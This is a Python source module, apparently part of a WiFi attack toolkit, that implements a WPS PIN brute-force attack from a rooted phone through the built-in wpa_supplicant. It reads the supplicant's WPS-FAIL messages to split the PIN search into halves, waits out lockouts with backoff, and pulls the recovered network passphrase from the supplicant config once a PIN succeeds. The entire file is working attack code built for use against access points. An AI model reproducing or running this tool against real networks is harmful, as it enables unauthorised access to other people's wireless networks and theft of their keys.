"""Rooted WPS PIN attack through the phone's own ``wpa_supplicant``.

The normal WPS campaign (``wifi4.campaigns.pin.WpsCampaign``) builds EAP-WSC frames itself
and needs a monitor-mode card that can inject. Many rooted phones cannot do either. This
campaign runs the stock ``wpa_supplicant`` on the internal WiFi interface instead (ordinary
managed mode) and drives its control interface:

* ``WPS_PIN <bssid> <pin>`` starts one WPS PIN attempt; the supplicant does the whole
  association + EAP-WSC exchange.
* ``<3>WPS-SUCCESS`` means the PIN is correct; the received credential is read back from the
  supplicant's config file.
* ``<3>WPS-FAIL msg=.. config_error=..`` tells which half of the PIN was wrong:
  the supplicant checks the Registrar's R-Hash1 in M4 and R-Hash2 in M6, so ``msg=8`` (M4)
  is a wrong first half and ``msg=10`` (M6) means the first half was right and the second
  half is wrong (AP NACKs after M3/M5 show up as ``msg=7`` / ``msg=9``). That gives the same
  4+3+checksum sweep as the monitor-mode campaign: about 11,000 tries instead of 10^8.

The Java bridge (``RootSupplicant``) owns the root helper process.
"""

from __future__ import annotations

import asyncio
import time
import traceback

from wifi4.campaigns.pin import CampaignState
from wifi4.campaigns.wps import known_pins
from wifi4.campaigns.wps import pins as pinmod
from wifi4.campaigns.wps.lock import LockTracker


class Outcome:
    """One ``WPS_PIN`` attempt's result, as reported by the supplicant."""

    def __init__(self, kind: str, psk: str = "", details: str = "", config_error=None):
        self.kind = kind          # success | first_half_wrong | second_half_wrong | locked |
        #                           timeout | refused | start_failed | error
        self.psk = psk or ""
        self.detail = details or ""
        self.config_error = config_error


def _unquote(value: str) -> str:
    value = value.strip()
    if len(value) >= 2 and value[0] == '"' and value[-1] == '"':
        return value[1:-1]
    return value


def psk_from_config(text: str) -> str:
    """The network key (psk / wep_key0) the supplicant received and saved after WPS."""
    if not text:
        return ""
    key = ""
    inside = False
    for raw in text.splitlines():
        line = raw.strip()
        if line.startswith("network={"):
            inside = True
            key = ""
            continue
        if not inside:
            continue
        if line == "}":
            if key:
                return key
            inside = False
            continue
        if line.startswith("psk="):
            candidate = _unquote(line[4:])
            if candidate:
                key = candidate
        elif line.startswith("wep_key0="):
            candidate = _unquote(line[9:])
            if candidate and not key:
                key = candidate
    return key


def classify_event(line: str):
    """Map one supplicant event line to ``(kind, detail, config_error)``, or ``(None, ..)``."""
    text = (line or "").strip()
    if not text:
        return None, "", None
    if text.startswith("<"):
        end = text.find(">")
        if end != -1:
            text = text[end + 1:].strip()
    if text.startswith("ERROR "):
        return "error", text[6:].strip(), None
    if text.startswith("WPS-SUCCESS"):
        return "success", "", None
    if text.startswith("WPS-TIMEOUT"):
        return "timeout", "WPS timed out", None
    if text.startswith("WPS-FAIL"):
        fields = {}
        for part in text.split()[1:]:
            if "=" in part:
                name, value = part.split("=", 1)
                fields[name] = value
        msg = fields.get("msg")
        config_error = None
        if "config_error" in fields:
            try:
                config_error = int(fields["config_error"])
            except ValueError:
                config_error = None
        detail = "WPS-FAIL msg=%s config_error=%s" % (msg or "?", fields.get("config_error", "?"))
        if config_error == 15:
            return "locked", "WPS setup locked (config_error 15)", 15
        if config_error == 16:
            return "timeout", detail, 16
        if msg in ("7", "8"):
            # NACK after our M3 (AP rejected the first half) or failed M4 R-Hash1 check.
            return "first_half_wrong", detail, config_error
        if msg in ("9", "10"):
            # NACK after our M5 or failed M6 R-Hash2 check: first half was right.
            return "second_half_wrong", detail, config_error
        if msg in ("11", "12"):
            return "refused", detail, config_error
        if not msg or msg == "0":
            return "timeout", detail, config_error
        return "refused", detail, config_error
    return None, "", None


class SupplicantWpsCampaign:
    """WPS PIN sweep driven through wpa_supplicant; no monitor mode or injection needed."""

    key = "pin"
    _ATTEMPT_TIMEOUT = 25.0
    _TIMEOUT_RETRIES = 1
    _REFUSAL_BAIL = 3
    _MAX_LOCKS_NO_PROGRESS = 5

    def __init__(self, bridge, ap, settings=None):
        self.bridge = bridge
        self.ap = ap
        self.target = ap
        self.bssid = str(getattr(ap, "bssid", "") or "").lower()
        self.ssid = str(getattr(ap, "ssid", "") or "")
        self.stopped = False
        self._task = None
        self.log = lambda _line: None
        self.status = "idle"       # idle | running | locked | found | failed | stopped | error
        self.fail_reason = ""
        self.state = CampaignState(bssid=self.bssid, ssid=self.ssid)
        self.lock = LockTracker()
        oui_pins = known_pins.known_pins_for(self.bssid)
        self._common_pins = list(dict.fromkeys(oui_pins + list(pinmod.COMMON_PINS)))
        self._last_logged = None
        self.fail_reason = ""

    # ---- lifecycle (same surface opx_wifi4 expects from a campaign) ----------

    def run(self, write_log):
        self.log = write_log or (lambda _line: None)
        self.stopped = False
        self._task = asyncio.create_task(self._drive())
        return True

    def request_stop(self):
        self.stopped = True

    async def stop(self):
        self.stopped = True
        if self._task is not None:
            await self._task

    @property
    def done(self):
        return self._task is not None and self._task.done()

    async def _drive(self):
        try:
            await self._loop()
        finally:
            try:
                await self._teardown()
            except Exception:
                traceback.print_exc()

    async def _teardown(self):
        try:
            self.bridge.stop()
        except Exception:
            traceback.print_exc()

    # ---- helpers -------------------------------------------------------------

    def _say(self, line: str):
        try:
            self.log(line)
        except Exception:
            pass

    def _command(self, command: str) -> str:
        try:
            return str(self.bridge.command(command) or "").strip()
        except Exception as exc:
            traceback.print_exc()
            return "FAIL %s" % (exc,)

    async def _nap(self, seconds: float):
        end = time.monotonic() + max(0.0, seconds)
        while not self.stopped and time.monotonic() < end:
            await asyncio.sleep(min(0.25, max(0.01, end - time.monotonic())))

    def status_under_dash(self, array, now: float):
        st = self.state
        if st.found_pin is not None:
            lines = ["WPS PIN (wpa_supplicant): found %s" % (st.found_pin or "<empty>")]
            if st.found_psk:
                lines.append("PSK: %s" % st.found_psk)
            return lines
        if self.status == "locked":
            return ["WPS PIN (wpa_supplicant): %d tried - AP locked, waiting" % st.tested]
        if st.phase == "second_half" and st.first_half:
            return ["WPS PIN (wpa_supplicant): first half %s, second half %d/1000"
                    % (st.first_half, st.p2_index)]
        return ["WPS PIN (wpa_supplicant): %d tried - no monitor mode needed" % st.tested]

    # ---- keyspace (same 4+3+checksum sweep as wifi4's WpsCampaign) -----------

    def _next_pin(self):
        st = self.state
        if st.phase == "common":
            while st.common_index < len(self._common_pins):
                candidate = self._common_pins[st.common_index]
                if candidate[:4] in st.dead_first_halves:
                    st.common_index += 1
                    continue
                return candidate
            st.phase = "first_half"
        if st.phase == "first_half":
            while st.p1_index < 10000:
                first4 = "%04d" % st.p1_index
                if first4 in st.dead_first_halves:
                    st.p1_index += 1
                    continue
                return pinmod.full_pin(first4, "000")
            st.phase = "failed"
            return None
        if st.phase == "second_half" and st.first_half is not None:
            while st.p2_index < 1000:
                middle = "%03d" % st.p2_index
                if middle == st.skip_middle:
                    st.p2_index += 1
                    continue
                return pinmod.full_pin(st.first_half, middle)
            st.phase = "failed"
            return None
        return None

    # ---- the sweep -----------------------------------------------------------

    async def _read_psk(self) -> str:
        for _ in range(8):
            text = ""
            try:
                text = str(self.bridge.readConfig() or "")
            except Exception:
                traceback.print_exc()
            key = psk_from_config(text)
            if key:
                return key
            await self._nap(0.4)
        return ""

    async def _attempt(self, pin: str) -> Outcome:
        command = "WPS_PIN %s %s" % (self.bssid, pin)
        reply = self._command(command)
        if not reply or reply.startswith("FAIL") or reply.startswith("ERROR"):
            # The AP may not be in the supplicant's BSS table yet: scan once and try again.
            self._command("SCAN")
            await self._nap(2.5)
            if self.stopped:
                return Outcome("error", details="stopped")
            reply = self._command(command)
            if not reply or reply.startswith("FAIL") or reply.startswith("ERROR"):
                self._command("WPS_CANCEL")
                return Outcome("start_failed",
                               details="wpa_supplicant could not start WPS "
                                       "(AP not reachable or WPS busy)")
        deadline = time.monotonic() + self._ATTEMPT_TIMEOUT
        outcome = None
        while not self.stopped and time.monotonic() < deadline:
            line = self.bridge.pollEvent(200)
            await asyncio.sleep(0.01)
            if not line:
                continue
            kind, detail, config_error = classify_event(line)
            if kind is None:
                continue
            if kind == "success":
                psk = await self._read_psk()
                outcome = Outcome("success", psk=psk)
                break
            if kind == "timeout":
                outcome = Outcome("timeout", details=detail, config_error=config_error)
                break
            if kind == "error":
                outcome = Outcome("error", details=detail)
                break
            outcome = Outcome(kind, details=detail, config_error=config_error)
            break
        if outcome is None:
            if self.stopped:
                outcome = Outcome("error", details="stopped")
            else:
                outcome = Outcome("timeout", details="no reply from the AP")
        if outcome.kind != "success":
            self._command("WPS_CANCEL")
        return outcome

    async def _wait_lock(self, delay: float):
        self.status = "locked"
        self.lock.begin_lock()
        self._say("AP reports WPS locked - waiting %.0fs" % delay)
        await self._nap(delay)
        self.lock.end_lock()
        self._command("WPS_CANCEL")
        if not self.stopped:
            self.status = "running"

    async def _loop(self):
        self.status = "running"
        if self.stopped:
            return
        try:
            iface = str(self.bridge.start())
        except Exception as exc:
            self.status = "error"
            self.fail_reason = "wpa_supplicant could not start: %s" % (exc,)
            self._say(self.fail_reason)
            return
        self._say("WPS supplicant started on %s (no monitor mode needed)" % iface)
        if self.bssid:
            self._say("Target %s (%s)" % (self.ssid or "?", self.bssid))
        self._command("SCAN")
        await self._nap(2.0)

        consecutive_refusals = 0
        locks_without_progress = 0
        timeouts = 0
        while not self.stopped:
            pin = self._next_pin()
            if pin is None:
                if self.state.phase == "failed" and not self.fail_reason:
                    self.fail_reason = "WPS PIN sweep exhausted its candidates"
                self.status = "found" if self.state.found_pin is not None else "failed"
                if self.state.found_pin is None:
                    self._say("WPS PIN sweep finished without a match")
                break
            self.state.attempts += 1
            outcome = await self._attempt(pin)
            if self.stopped:
                break
            kind = outcome.kind

            if kind == "locked":
                locks_without_progress += 1
                if locks_without_progress > self._MAX_LOCKS_NO_PROGRESS:
                    self.status = "failed"
                    self.fail_reason = ("WPS locked for %d cycles without PIN progress"
                                        % self._MAX_LOCKS_NO_PROGRESS)
                    break
                self.lock.note_setup_locked()
                await self._wait_lock(self.lock.backoff())
                continue

            if kind in ("refused", "start_failed", "error"):
                consecutive_refusals += 1
                if kind == "error" and "helper stopped" in outcome.detail:
                    self.status = "error"
                    self.fail_reason = outcome.detail
                    self._say(outcome.detail)
                    break
                self._say("%s -> %s" % (pin, outcome.detail or kind))
                if consecutive_refusals >= self._REFUSAL_BAIL:
                    self.status = "failed"
                    self.fail_reason = outcome.detail or "AP refused WPS before M1"
                    break
                await self._nap(1.0)
                continue
            consecutive_refusals = 0

            if kind == "timeout":
                timeouts += 1
                if timeouts <= self._TIMEOUT_RETRIES:
                    continue
                timeouts = 0
                kind = ("second_half_wrong" if self.state.phase == "second_half"
                        else "first_half_wrong")
            else:
                timeouts = 0

            locks_without_progress = 0
            self.lock.note_progress()
            self.state.tested += 1

            if kind == "success":
                psk = outcome.psk or ""
                self.state.found_pin = pin
                self.state.found_psk = psk
                self.state.phase = "done"
                self.status = "found"
                self._say("WPS PIN found: %s%s" % (pin, ("  PSK: %s" % psk) if psk else ""))
                break

            if kind == "second_half_wrong":
                if self.state.phase != "second_half":
                    self.state.first_half = pin[:4]
                    self.state.phase = "second_half"
                    self.state.p2_index = 0
                    self.state.skip_middle = pin[4:7]
                    self._say("%s -> first half OK (%s????)" % (pin, pin[:4]))
                else:
                    self.state.p2_index += 1
                    if self.state.p2_index % 25 == 0:
                        self._say("second half %d/1000 (first half %s)"
                                  % (self.state.p2_index, self.state.first_half))
            else:  # first_half_wrong
                if self.state.phase == "common":
                    if pin[:4] not in self.state.dead_first_halves:
                        self.state.dead_first_halves.append(pin[:4])
                    self.state.common_index += 1
                    self._say("%s -> wrong" % pin)
                elif self.state.phase == "first_half":
                    self.state.p1_index += 1
                    if self.state.p1_index % 25 == 0:
                        self._say("first half %d/10000 tested" % self.state.p1_index)
                elif self.state.phase == "second_half":
                    if pin[:4] not in self.state.dead_first_halves:
                        self.state.dead_first_halves.append(pin[:4])
                    self.state.first_half = None
                    self.state.skip_middle = None
                    self.state.p2_index = 0
                    self.state.phase = "common"
                    self._say("first half no longer valid; back to the common PINs")
        if self.stopped and self.status == "running":
            self.status = "stopped"
        if self.status == "running":
            self.status = "failed"
